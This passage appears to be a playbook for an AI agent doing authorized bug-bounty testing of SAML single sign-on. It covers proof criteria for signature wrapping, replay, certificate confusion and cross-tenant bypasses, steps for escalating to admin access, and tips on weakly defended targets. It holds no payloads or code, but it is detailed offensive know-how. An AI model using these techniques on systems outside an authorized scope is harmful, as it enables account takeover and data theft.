this target's serialiser, not a finding. Record via `record_fact` per variant and,
on a positive, report through the platform path below (`report_finding` with
`vulnclass="saml"`, the decoded pass-1/pass-2 diff as evidence).

## Validation

1. **Signature wrapping**: a forged-identity response is accepted, a session is created, and the
   protected page proves the forged identity (name, email, role marker); forged and accepted
   pairs are both stored.
2. **Replay**: the exact capture creates a session in a new session after the advertised window,
   with replay and original timestamps recorded, and the new session reads a protected page.
3. **Comment or C14N differential**: the same bytes produce different extracted identities (or
   the edit is accepted where an identical-length non-comment edit is rejected), and the session
   marker matches the attacker-chosen value.
4. **Certificate confusion**: an assertion signed with the tester's key is accepted, the
   certificate in the message is visible in the accepted artifact, and the IdP did not sign it.
5. **Condition bypass**: expired, future-dated, wrong-audience or wrong-recipient assertions are
   accepted and produce a session that reads protected data.
6. **Unsolicited or cross-SP acceptance**: a response with no InResponseTo, or an assertion
   minted for another SP or tenant, yields a session with data behind that boundary.
7. **Session lifecycle**: the pre-authentication session id survives login (fixation), or the SP
   session still reads protected data after IdP logout (SLO gap), with both request times shown.
8. **Parser delivery**: a DOCTYPE in the SAMLResponse resolves or errors in a way that proves the
   parser ran before signature validation; report the entity under `xxe`, report the ordering
   here only as supporting evidence.

## False positives

- The SP rejects every edited document with a signature error while the unmodified replay
  succeeds: that is a working validator, not a bypass; the replay is the finding.
- The ACS returns 200 with the login page, a generic error, or a redirect to login. A 200 is not
  a session; check the authenticated marker.
- The forged NameID appears only inside an error message that echoes the XML. Reflection is not
  acceptance.
- The replay succeeds only in the same browser session with the same cookie. An ACS that
  re-authenticates an already-authenticated session is expected behavior.
- The P3 signature error names a certificate problem: the certificate was parsed, not trusted.
  Combine with an accepted session before filing.
- Audience "bypass" produced a session that reads nothing and shows a profile error. A login with
  no data behind the other tenant's boundary is not cross-tenant impact.
- A comment changes the NameID string but the SP re-reads identity from an immutable ID: the
  visible value changed, identity did not.
- A 302 after the ACS points at an attacker origin but carried no session cookie and no
  assertion-derived value: that is an open redirect, grade it as one.
- The IdP-initiated flow works for a normal user without modification. Unsolicited acceptance is
  a finding only when it bypasses a check the SP claims to enforce, and you state which.

## Chain to impact

| Primitive proven here | What it gives | Next step and owner |
|---|---|---|
| XSW or unsigned-assertion acceptance | Session as an attacker-chosen user, often an administrator | Enumerate admin functions with that session; report the highest action proven |
| Cross-SP or cross-tenant acceptance | Data behind another tenant's boundary | Read one record belonging to the other tenant, then stop before bulk export |
| RelayState redirect after a valid assertion | A redirect carrying the user or session toward attacker control | Chain with an OAuth code flow (`oauth`) or a session-fixation primitive |
| Replay acceptance | Repeated access without re-authentication; persistence from a leaked response | Pair with a long-lived session to show persistence over hours |
| Certificate trust failure | Full assertion forgery for any user | Combine with condition removal for an unsolicited admin session |
| DOCTYPE in the ACS | File read or SSRF as the SP service account | Hand the parser payload to `xxe`; SAML delivery is the entry |
| SLO or timeout gap | Shared-workstation and stolen-laptop access after logout | Prove with a protected action, not only a page load |
| NameID normalization collision | Login as another user through identifier ambiguity | Show the victim's data in the resulting session |
| Attribute or role injection | Privilege escalation inside the SP, tenant switch | Diff entitlements, then perform one elevated action |

Impact is graded by the action proven, not the class name. A forged assertion that lands on a
profile page is account takeover only when the profile page is the account; the same bug landing
in the billing console is the larger address.

## Evidence bar

A reportable SAML finding carries, at minimum:

- Baseline request pair and forged pair, raw HTTP with cookies and timestamps; the pair lives in
  the platform (`traffic_search` then `traffic_get`).
- The decoded XML before and after, with the mutation location marked; a diff is enough.
- Which signature covers which element: Reference URI, signed element ID, and whether the
  accepted element is the signed one.
- The identity proof: the authenticated page or API response with account identifier and a
  privilege marker, fetched with the forged session, next to the same page for the baseline.
- For replay: original timestamps, replay timestamps, and the session difference.
- For conditions: the exact accepted value (expired date, wrong audience, missing InResponseTo)
  in the decoded artifact, not a description of it.
- The negative controls: at least one rejected probe, so the accepted one is a result rather than
  a permanently permissive endpoint.
- The scope statement: which account, host and tenant, and what the forged identity could reach
  that the tester's own identity could not.

## Platform execution path

1. `chain-building` with `vulnclass="saml"` (or `family="protocols"` when the name does not
   resolve) for the chain skeleton and proof bar before the first probe.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the host, SSO tenant
   and class are in scope and payable; `action="detail"` when policy bounds identity testing or
   severity is contested.
3. `traffic_search` with `host` and `body_contains="SAMLResponse"` (plus `contains="saml"` for the
   redirect stage) to find the capture; `traffic_get` with the row `id` for the raw pair;
   `traffic_blob` with the `hash` when the body was truncated. Reuse the capture instead of
   replaying a login by hand.
4. `obsidra_test_account` with `action="plan"` and `host` to validate the registration path;
   `action="register"` with `max_accounts=2` for tester and victim identities; `action="reveal"`
   only when a login needs the credential; `action="email_check"` for IdP mail; `action="delete"`
   at the end.
5. `browser_session` with `action="open"` then `action="navigate"` to drive the SP-initiated
   login when the IdP needs a real browser, `action="checkpoint"` around the ACS POST,
   `action="screenshot"` for the authenticated marker, `action="har"` to import the captured flow
   when the IdP is interactive. Imported rows are evidence through `traffic_search`.
6. `js_pipeline` for SAML endpoint paths and provider configuration in JS bundles; `recon_run`
   (wayback or commoncrawl) for retired ACS paths and old metadata endpoints still trusting an
   older certificate.
7. `record_fact` once per probe row: `summary` is the verdict, `detail` carries the mutation, the
   signed element and the validation error, `evidence` is the status/length/identity line,
   `confidence` is `observed` or `inferred`, and `facts[]` batches matrix rows.
8. `report_finding` with `vulnclass="saml"`, a `name` that is class plus endpoint within 96
   characters, `severity`, `summary`, `evidence` (accepted pair, decoded diff, identity proof),
   `description` (root cause: which check is missing, no tool narration), `impact` (identity and
   data reached), `remediation` (pin the IdP certificate, verify the exact element read, enforce
   audience and freshness, cache assertion IDs), `asset_ids`, `intent_id`, `traffic_refs`.
9. `bind_finding_traffic` with the `finding_id` from `report_finding` and roles `baseline`,
   `proof`, `verification`, `supporting`; then `get_finding_traffic` and `update_finding_report`
   with the `evidence_version` actually read; `list_findings` first, because one root cause is one
   finding even when two SPs share the library.
10. `oob_create`/`oob_hits` for parser tests needing a callback; `honeypot_check` before a long
    replay or login loop; `update_finding_escalation` and `confirm_finding_escalation` when a
    second class raises the impact.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `vendor-012` | Canonicalization, not cryptography: the signature is enveloped and covers a canonicalized subtree, so moving the signed element and injecting an unsigned one leaves it valid while the SP reads the attacker assertion. Test XSW and C14N variants first, then check the XML library for version quirks. |
| `vendor-020` | Optional elements gated by a boolean: when a patch removes a validation flag, the bypass is the absent-element path. Test it on SAML attribute statements. |
| `synack-005` | Any XML consumer, including SAML, gets a DOCTYPE probe; the parser can run before or independently of verification, and a reflected DOCTYPE with a 200 is not proof of entity expansion. |
| `synack-056` | An error that names a certificate or validator proves the component parsed attacker bytes; a rejected operation is inconclusive until execution is confirmed out of band. Identity fields are injection surfaces. |
| `vendor-005` | New SAML bypasses keep appearing below the headline techniques; the method lesson is channel-first testing: enumerate every observable before declaring a variant unexploitable. |
| `vendor-004` | Prefer the boundary where two components interpret the same bytes differently (signature canonicalization is named); when reasoning "that cannot be exploitable", schedule the experiment instead. |
| `vendor-002` | Identity is parsed more than once: an email-shaped NameID validated by the SP's allowlist and consumed by a mailer or user lookup can resolve differently than it validates. Prove the resulting account with a real read. |
| `synack-017` | A 302 can carry data: inspect redirect bodies and Content-Length; replay a token from another issuer to test aud/iss; treat every field that selects a code path as an input, degenerate value first. |
| `vendor-025` | URL joining is its own parser: `//host`, `/%2Fhost` and absolute URLs replace the authority. Test metadata fetch and RelayState sinks with those shapes. |

## Pro tips

1. Decode and diff the full response XML: element order or an added attribute decides the verdict.
2. SAMLRaider automates the XSW family; manual placement catches consumers the toolkit misses.
3. Test IdP-initiated and SP-initiated flows separately, and test whether the SP validates the
   certificate chain or only the signature against the embedded certificate.
5. Time conditions are loosely enforced; replay at 1, 5, 15 and 60 minutes, not only after the
   documented window.
6. Multi-tenant environments are the highest-yield target: assertions cross tenant boundaries
   through misconfigured audience and trust settings.
7. Look for debug or test SAML endpoints that accept unsigned or unencrypted assertions; staging
   hosts stay reachable after launch.
8. Disable JavaScript and re-run the flow: some SPAs parse the assertion in the browser, and the
   server path behind them is weaker.
9. Re-test fixed SAML bugs: a fix for one XSW variant often leaves the others exploitable.
10. Internal tooling (corp domains, employee dashboards, admin portals) usually has weaker SAML
    validation than the customer product and still carries real impact.

## Summary

SAML security is a chain of validations that must agree on the same element: the signature covers
the exact assertion the SP reads, the certificate is the pinned IdP certificate, conditions cover
time and audience, the response answers an outstanding request, and the session expires with the
assertion. Each missing link is a distinct attack, and the proof is always an accepted forged
pair plus the data the forged identity could read.
